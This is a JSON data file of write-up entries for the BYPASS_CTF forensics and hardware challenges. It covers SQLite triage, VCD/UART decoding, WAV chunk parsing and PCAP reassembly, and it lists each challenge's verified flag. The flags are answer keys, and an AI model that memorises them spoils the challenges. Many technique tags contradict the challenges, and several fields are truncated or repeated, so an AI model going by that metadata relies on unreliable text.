    "markdown": "# Quarantine Ward Six\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** SQLite Forensics, Heap / ROP Pwn, SQLi / Web\n\n## Challenge Description\n> Approach-First SQLite Forensics & Chained Cryptographic Recovery: 31-Patient Chain Reconstruction, Job-Shop Branch-and-Bound & 22-Page sealed_notes Decryption\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/quarantine-ward-six/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/quarantine-ward-six)\n- **Key Artifacts:** `chal`, `lib.py`, `p1.py`, `p2.py`, `p3.py`\n\n## Challenge Overview & Key Insight\nQuarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf).\n\n**Recon & Observations:** Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:\n\n## Step-by-Step Approach / Exploit / Math\n3.1 Artifact Triage & Integrity Verification Initial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file. 3.2 Patient Chain Reconstruction & Native Token Derivation\n\n1. Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens\n2. Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:\n3. Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification\n4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.\n5. Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}\n```\n\n## Takeaway\nDatabase Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/quarantine-ward-six",
    "artifactLabel": "artifacts/Forensics/quarantine-ward-six/",
    "artifactFiles": [
      "chal",
      "lib.py",
      "p1.py",
      "p2.py",
      "p3.py"
    ]
  },
  {
    "id": "forensics-saint-mary-s-circuit",
    "slug": "saint-mary-s-circuit",
    "title": "Saint Mary's Circuit",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "VCD / Logic Trace",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Hardware & Digital Logic Forensics: CONFIG9/SEALED9 Hamming(12,8) Unwrapping, stage2.vcd Bus Calibration & 21-Record Chained FWR3 Solving",
    "objective": "Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers...",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "keySteps": [
      "Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M",
      "Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.",
      "Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py."
    ],
    "codeSnippet": "",
    "takeaway": "Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Saint Mary's Circuit"
      }
    ],
    "markdown": "# Saint Mary's Circuit\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, Reed-Solomon / ECC, VCD / Logic Trace, Heap / ROP Pwn\n\n## Challenge Description\n> Approach-First Hardware & Digital Logic Forensics: CONFIG9/SEALED9 Hamming(12,8) Unwrapping, stage2.vcd Bus Calibration & 21-Record Chained FWR3 Solving\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nSaint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers...\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n1. Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M\n2. Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\n4. Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_pul53_r3fu53d_70_d13}\n```\n\n## Takeaway\nSolver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.\n"
  },
  {
    "id": "forensics-seattle-subway-echo",
    "slug": "seattle-subway-echo",
    "title": "Seattle Subway Echo",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving e",
    "objective": "Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2.",
    "keySteps": [
      "1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`",
      "Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,",
      "Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1.",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca"
    ],
    "codeSnippet": "import struct, json, zlib, hashlib\n\nWAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'\nDISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'\n\ndef load_cts():\n    with open(WAV_PATH, 'rb') as f:\n        raw = f.read()\n    chunks = {}\n    pos = 12\n    while pos + 8 <= len(raw):\n        cid = raw[pos:pos+4]\n        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]\n        chunks[cid] = raw[pos+8:pos+8+csize]\n        pos += 8 + csize + (csize & 1)\n    ecar = chunks[b'ecAR']\n    cts = []\n    p = 0\n    while p < len(ecar):\n        ln = struct.unpack('>I', ecar[p:p+4])[0]\n        p += 4\n        cts.append(ecar[p:p+ln])\n        p += ln\n    return cts\n\ndef decrypt_layer(ct, seq, prev):\n    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    comp = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(comp)\n\ndef parse_lnp3(data):\n    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'\n    p = 4\n    recs = []\n    while p < len(data):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Seattle Subway Echo"
      }
    ],
    "markdown": "# Seattle Subway Echo\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving e\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/seattle subway/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/seattle%20subway)\n- **Key Artifacts:** `Seattle_Subway_Echo.wav`, `dispatch-output.txt`, `inspect_audio.py`, `mimo-output.txt`, `recover_dispatch.py`\n\n## Challenge Overview & Key Insight\nBeneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form.\n\n**Recon & Observations:** Analyzed provided Forensics artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2.\n\n1. 1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`\n2. Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,\n3. Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1.\n4. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca\n\n## Key Commands / Script\n```python\nimport struct, json, zlib, hashlib\n\nWAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'\nDISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'\n\ndef load_cts():\n    with open(WAV_PATH, 'rb') as f:\n        raw = f.read()\n    chunks = {}\n    pos = 12\n    while pos + 8 <= len(raw):\n        cid = raw[pos:pos+4]\n        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]\n        chunks[cid] = raw[pos+8:pos+8+csize]\n        pos += 8 + csize + (csize & 1)\n    ecar = chunks[b'ecAR']\n    cts = []\n    p = 0\n    while p < len(ecar):\n        ln = struct.unpack('>I', ecar[p:p+4])[0]\n        p += 4\n        cts.append(ecar[p:p+ln])\n        p += ln\n    return cts\n\ndef decrypt_layer(ct, seq, prev):\n    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    comp = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(comp)\n\ndef parse_lnp3(data):\n    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'\n    p = 4\n    recs = []\n    while p < len(data):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/seattle%20subway",
    "artifactLabel": "artifacts/Forensics/seattle subway/",
    "artifactFiles": [
      "Seattle_Subway_Echo.wav",
      "dispatch-output.txt",
      "inspect_audio.py",
      "mimo-output.txt",
      "recover_dispatch.py"
    ]
  },
  {
    "id": "forensics-wlf-courier-intercept",
    "slug": "wlf-courier-intercept",
    "title": "WLF Courier Intercept",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}",
    "techniques": [
      "PCAP / Network",
      "DSP / Audio",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "Category: Forensics | Covert Channel & Artifact Triage",
    "objective": "Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.",
    "triage": "Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.",
    "approach": "The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.",
    "keySteps": [
      "Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,",
      "Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration",
      "Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.",
      "Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before...",
      "Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})"
    ],
    "codeSnippet": "",
    "takeaway": "Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "PCAP / Network",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Courier Intercept"
      }
    ],
    "markdown": "# WLF Courier Intercept\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** PCAP / Network, DSP / Audio, LSB / Stego, Heap / ROP Pwn\n\n## Challenge Description\n> Category: Forensics | Covert Channel & Artifact Triage\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nForensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\n\n**Recon & Observations:** Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\n\n## Step-by-Step Approach / Exploit / Math\nThe following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.\n\n1. Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,\n2. Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration\n3. Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.\n4. Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before...\n5. Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}\n```\n\n## Takeaway\nFigure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})\n"
  },
  {
    "id": "forensics-wlf-midnight-dispatch",
    "slug": "wlf-midnight-dispatch",
    "title": "WLF Midnight Dispatch",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}",
    "techniques": [
      "Forensics"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.",
    "objective": "Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.",
    "triage": "Inspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.",
    "approach": "=== SR9 FRAME FILTERING === Invalid CRC32: 134 Invalid epoch: 134 Invalid flow tuple: 0 === STREAM RECONSTRUCTION === Stream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK Stream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK Stream 2: mask=887ab79505543473 chunks=106 SHA256=OK Stream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK Stream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK Stream 5: mask=a === INNER PCAP REASSEMBLY === IPv4 packets: 1405 Complete UDP datagrams: 703 LDC3: 1 LDP3: 8...",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Midnight Dispatch"
      }
    ],
    "markdown": "# WLF Midnight Dispatch\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Forensics\n\n## Challenge Description\n> Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Forensics/wlf midnight dispatch/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/wlf%20midnight%20dispatch)\n- **Key Artifacts:** `WLF_Midnight_Dispatch.pcap`, `archive-output.txt`, `dispatch-output.txt`, `inspect_capture.py`, `pcap_utils.py`\n\n## Challenge Overview & Key Insight\nRecover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.\n\n**Recon & Observations:** Inspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.\n\n## Step-by-Step Approach / Exploit / Math\n=== SR9 FRAME FILTERING === Invalid CRC32: 134 Invalid epoch: 134 Invalid flow tuple: 0 === STREAM RECONSTRUCTION === Stream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK Stream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK Stream 2: mask=887ab79505543473 chunks=106 SHA256=OK Stream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK Stream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK Stream 5: mask=a === INNER PCAP REASSEMBLY === IPv4 packets: 1405 Complete UDP datagrams: 703 LDC3: 1 LDP3: 8...\n\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/wlf%20midnight%20dispatch",
    "artifactLabel": "artifacts/Forensics/wlf midnight dispatch/",
    "artifactFiles": [
      "WLF_Midnight_Dispatch.pcap",
      "archive-output.txt",
      "dispatch-output.txt",
      "inspect_capture.py",
      "pcap_utils.py"
    ]
  },
  {
    "id": "hardware-dead-air",
    "slug": "dead-air",
    "title": "Dead Air",
    "category": "Hardware",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}",
    "techniques": [
      "RSA",
      "VCD / Logic Trace",
      "LSB / Stego",
      "ELF / Binary RE"
    ],
    "summary": "dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clockin",
    "objective": "dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters.",
    "triage": "Analyzed provided Hardware artifacts.",
    "approach": "#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag.",
    "keySteps": [
      "Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w",
      "Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to",
      "Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1'...",
      "Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^...",
      "De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) )..."
    ],
    "codeSnippet": "with open('dead_air/handout/capture.vcd') as f:\n    lines = f.read().splitlines()\n\nd_events = []\nt = 0\nfor line in lines:\n    if line.startswith('#'):\n        t = int(line[1:])\n    elif line == '0d' or line == '1d':\n        d_events.append((t, int(line[0])))\n\nbit_t = 42633015  # ps per bit (~23,456 baud)\nbits = []\nfor i in range(len(d_events) - 1):\n    val = d_events[i][1]\n    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t\n    bits.append(str(val) * count)\nbitstr = ''.join(bits) + str(d_events[-1][1])\n\n# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)\nframes = []\ni = 0\nwhile i < len(bitstr):\n    if bitstr[i] == '0':\n        data = bitstr[i + 1:i + 9]\n        assert bitstr[i + 9] == '1'\n        frames.append(int(data[::-1], 2))\n        i += 10\n    else:\n        i += 1\n\n# Group into 3-byte packets [index, payload, checksum] and filter valid ones\nvalid = {}\nfor k in range(0, len(frames), 3):\n    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]\n    if (idx ^ payload) == chk:\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Dead Air"
      }
    ],
    "markdown": "# Dead Air\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, VCD / Logic Trace, LSB / Stego, ELF / Binary RE\n\n## Challenge Description\n> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clockin\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Hardware/dead air/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/dead%20air)\n- **Key Artifacts:** `handout (1).zip`, `solve.py`, `solver-output.txt`, `uart-output.txt`\n\n## Challenge Overview & Key Insight\ndead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters.\n\n**Recon & Observations:** Analyzed provided Hardware artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag.\n\n1. Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w\n2. Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to\n3. Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1'...\n4. Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^...\n5. De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) )...\n\n## Key Commands / Script\n```python\nwith open('dead_air/handout/capture.vcd') as f:\n    lines = f.read().splitlines()\n\nd_events = []\nt = 0\nfor line in lines:\n    if line.startswith('#'):\n        t = int(line[1:])\n    elif line == '0d' or 